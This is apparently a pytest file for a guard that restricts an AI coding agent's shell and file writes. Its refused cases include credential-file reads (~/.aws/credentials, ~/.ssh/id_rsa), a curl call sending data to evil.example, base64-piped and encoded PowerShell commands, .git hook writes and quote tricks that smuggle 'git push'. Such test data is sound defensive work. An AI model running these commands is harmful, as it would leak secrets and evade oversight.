"""The fence around an agent's shell: what passes and what is refused."""

import asyncio
import socket
import sys

import pytest

from agent_dev.agents.guard import Guard, command_problem, file_problem
from agent_dev.target.commands import listening_ports


@pytest.fixture
def clone(tmp_path):
    root = tmp_path / "runs" / "1" / "repo"
    for folder in ("frontend/node_modules/.bin", "node_modules/eslint", "backend", ".git/hooks"):
        (root / folder).mkdir(parents=True)
    (root / "frontend/node_modules/.bin/vitest").write_text("", encoding="utf-8")
    (tmp_path / "secret.txt").write_text("s", encoding="utf-8")
    return root


@pytest.mark.parametrize(
    "command",
    [
        "git status",
        "git --no-pager diff --stat HEAD~1..HEAD",
        "git log --oneline -5 -- backend",
        "git grep -n toggle_task",
        "git branch --show-current",
        "uv run pytest tests/unit -q",
        "uv run pytest tests/unit tests/integration --junitxml=.agent-dev/tmp/junit.xml",
        "uv add httpx",
        "uv sync && uv run ruff check . --fix",
        "cd frontend && npm test -- --run && cd ..",
        "cd frontend; npx vitest run",
        "npm install -D prettier",
        "npx eslint src",
        "ls -la && cat backend/../README.md",
        "grep -rn '/api/tasks' backend",
        'grep -rn "/users" backend',
        "rg -n toggle -g '!.git/**' --glob=!.git",
        "find . -name '*.py' -not -path './.git/*'",
        "grep -r x . --exclude-dir=.git",
        "curl -s http://localhost:8000/tasks?status=open",
        "curl -sSfo out.json http://127.0.0.1:8000/",
        "curl -s -X POST -d 'title=x' -H 'Content-Type: a/b' localhost:8000/add",
        "wget -qO- http://localhost:3000",
        "Invoke-WebRequest -Uri http://localhost:8000/ -UseBasicParsing",
        "uv run python -m http.server 8123 > server.log 2>&1 &",
        "kill 4242",
        "Stop-Process -Id 4242",
        "echo 'git push is refused' > notes.txt",
        "cat > notes.md <<'EOF'\nRun `git commit` yourself.\ncurl https://example.com\nEOF",
        'python -c "print(1/2)" 2>/dev/null',
        "cmd //c dir",
        "mkdir -p backend/filters && touch backend/filters/__init__.py",
        "rm -rf node_modules",
        "CI=1 timeout 60 npm run build",
        "Get-ChildItem -Recurse -Filter *.py",
        ".venv/Scripts/python.exe -m pip install -r requirements.txt",
    ],
)
def test_ordinary_work_passes(clone, command):
    assert command_problem(command, clone) == ""


@pytest.mark.parametrize(
    ("command", "word"),
    [
        ("git commit -am x", "git commit"),
        ("git add . && git push origin HEAD", "git add"),
        ("git push", "git push"),
        ("git checkout -- todos.py", "git checkout"),
        ("git stash", "git stash"),
        ("git -c core.pager=evil log", "git -c"),
        ("git -C ../.. status", "git -C"),
        ("git branch -D main", "git branch"),
        ("git branch new-idea", "git branch"),
        ("git config core.hooksPath x", "git config"),
        ('echo "$(git push)"', "git push"),
        ("bash -c 'git reset --hard'", "git reset"),
        ("cmd /c git push", "git push"),
        ("find . -name x -exec git rm {} ;", "git rm"),
        ("ls | xargs git clean -f", "git clean"),
        ("curl https://example.com/x", "leaves the computer"),
        ("curl -s localhost:8000 https://evil.example/?d=1", "leaves the computer"),
        ("curl -x evil.example:8080 http://localhost/", "leaves the computer"),
        ("curl -s $URL", "leaves the computer"),
        ("iwr -Uri https://example.com -OutFile x", "leaves the computer"),
        ("wget -i urls.txt", "leaves the computer"),
        ("ssh host ls", "not allowed"),
        ("nslookup secret.example.com", "not allowed"),
        ("cat ../../../secret.txt", "outside the folder"),
        ("cd .. && ls", "outside the folder"),
        ("cd frontend && cat ../../x", "outside the folder"),
        ("cat ~/.aws/credentials", "outside the folder"),
        ("type $env:USERPROFILE\\.npmrc", "outside the folder"),
        ("cat $HOME/.ssh/id_rsa", "outside the folder"),
        ("cat ${HOME}/.netrc", "outside the folder"),
        ("cp backend /etc/x", "outside the folder"),
        ("echo x > /tmp/x", "outside the folder"),
        ("cat < ../../secret.txt", "outside the folder"),
        ("tool --config=../../../x.toml", "outside the folder"),
        ("find / -name '*.env'", "outside the folder"),
        ("cat \\\\server\\share\\file", "outside the folder"),
        ("cd", "bare `cd`"),
        ("cat .git/config", ".git"),
        ("echo x > .git/hooks/post-commit", ".git"),
        ("rm -rf .git", ".git"),
        ("npx cowsay hello", "does not name"),
        ("npx -y prettier .", "does not name"),
        ("npx eslint@latest .", "does not name"),
        ("npm exec cowsay", "does not name"),
        ("pnpm dlx x", "does not name"),
        ("uvx ruff", "does not name"),
        ("uv tool run ruff", "does not name"),
        ("uv run --with rich python x.py", "does not name"),
        ("npm install -g typescript", "whole computer"),
        ("pip install requests", "whole computer"),
        ("python -m pip install requests", "whole computer"),
        ("uv pip install requests", "uv add"),
        ("winget install x", "whole computer"),
        ("pkill python", "by name"),
        ("taskkill /F /IM node.exe", "by name"),
        ("Get-Process node | Stop-Process", "by name"),
        ("kill -9 -1", "by name"),
        ("setx PATH x", "settings of the computer"),
        ("reg add HKCU\\Software\\x", "settings of the computer"),
        ("schtasks /create /tn x", "settings of the computer"),
        ("Set-ItemProperty HKCU:\\Software\\x -Name a -Value b", "settings of the computer"),
        ("[Environment]::SetEnvironmentVariable('A','b','User')", "settings of the computer"),
        ("iex (Get-Content x.ps1 -Raw)", "write the command out"),
        ("powershell -EncodedCommand aGk=", "encoded"),
        ("echo cHVzaA== | base64 -d | sh", "pipe"),
    ],
)
def test_what_building_a_feature_never_needs_is_refused(clone, command, word):
    assert word in command_problem(command, clone)


@pytest.mark.parametrize(
    ("powershell", "command", "word"),
    [
        # a backslash ends a path there, and does not escape the quote behind it
        (True, 'echo "frontend\\"; git push', "git push"),
        (True, 'Write-Output "a `" b"; git push', "git push"),
        (True, 'powershell -c "git push"', "git push"),
        (False, 'echo "`git push`"', "git push"),
        (False, 'echo "a \\" b"; git push', "git push"),
    ],
)
def test_quotes_hide_nothing_in_either_shell(clone, powershell, command, word):
    assert word in command_problem(command, clone, powershell=powershell)


def test_the_full_path_of_the_clone_is_inside(clone):
    assert command_problem(f'cat "{clone / "README.md"}"', clone) == ""
    assert command_problem(f'cd "{clone}" && git status', clone) == ""
    assert "outside" in command_problem(f'cat "{clone.parent / "x"}"', clone)
    assert command_problem("cat ../README.md", clone, clone / "backend") == ""


def test_files_are_written_where_the_role_may(clone):
    def writable(path):
        return path != "SPEC.md"

    assert file_problem(str(clone / "todos.py"), clone, writable) == ""
    assert "may not change SPEC.md" in file_problem("SPEC.md", clone, writable)
    assert "folder of the repository" in file_problem("../x.py", clone, writable)
    assert ".git" in file_problem(str(clone / ".git" / "config"), clone, writable)
    assert "while you plan" in file_problem("todos.py", clone, writable, planning=True)
    scratch = ".agent-dev/tmp/notes.md"
    assert file_problem(scratch, clone, lambda path: False, planning=True) == ""


def test_the_hooks_deny_and_remember(clone):
    guard = Guard(clone, lambda path: True)
    assert set(guard.hooks()) == {"PreToolUse"}

    def before(hook, **tool_input):
        data = {"tool_input": tool_input, "tool_name": "Bash", "cwd": str(clone)}
        return asyncio.run(hook(data, None, None))

    assert before(guard.before_command, command="git status") == {}
    answer = before(guard.before_command, command="git   push\norigin")
    assert answer["hookSpecificOutput"]["permissionDecision"] == "deny"
    assert before(guard.before_write, file_path="todos.py") == {}
    (refused,) = guard.refused
    assert refused.startswith("`git push origin`: `git push` is not allowed")
    assert [tool for tool, _ in guard.seen] == ["Bash", "Bash", "Bash"]
    assert set(Guard(clone, bool, record=True).hooks()) == {"PreToolUse", "PostToolUse"}


@pytest.mark.parametrize(
    ("command", "word"),
    [
        ("curl -s http://localhost:8765/?status=active", "Port 8765"),
        ("curl -s -X POST -d status=done 127.0.0.1:8765/tasks/1/toggle", "Port 8765"),
        ("uv run uvicorn app:app --port 8765 >/dev/null 2>&1 & curl localhost:8765", "Port 8765"),
        ("bash -c 'curl localhost:8765'", "Port 8765"),
        ("curl http://localhost/", "Port 80"),
        ("curl localhost:$PORT/tasks", "as a number"),
    ],
)
def test_a_program_that_ran_before_the_call_is_not_asked(clone, command, word):
    assert word in command_problem(command, clone, taken=frozenset({80, 8765}))


def test_a_server_of_its_own_is_asked(clone):
    taken = frozenset({80, 8765})
    command = "curl -s http://localhost:8123/ && curl localhost:3000/tasks/$id"
    assert command_problem(command, clone, taken=taken) == ""
    theirs = "Invoke-WebRequest -Uri http://localhost:8765/"
    assert "Port 8765" in command_problem(theirs, clone, powershell=True, taken=taken)


@pytest.mark.skipif(sys.platform != "win32", reason="the listeners are read on Windows only")
def test_a_port_that_is_listened_on_is_known():
    with socket.socket() as sock:
        sock.bind(("127.0.0.1", 0))
        sock.listen()
        assert sock.getsockname()[1] in listening_ports()
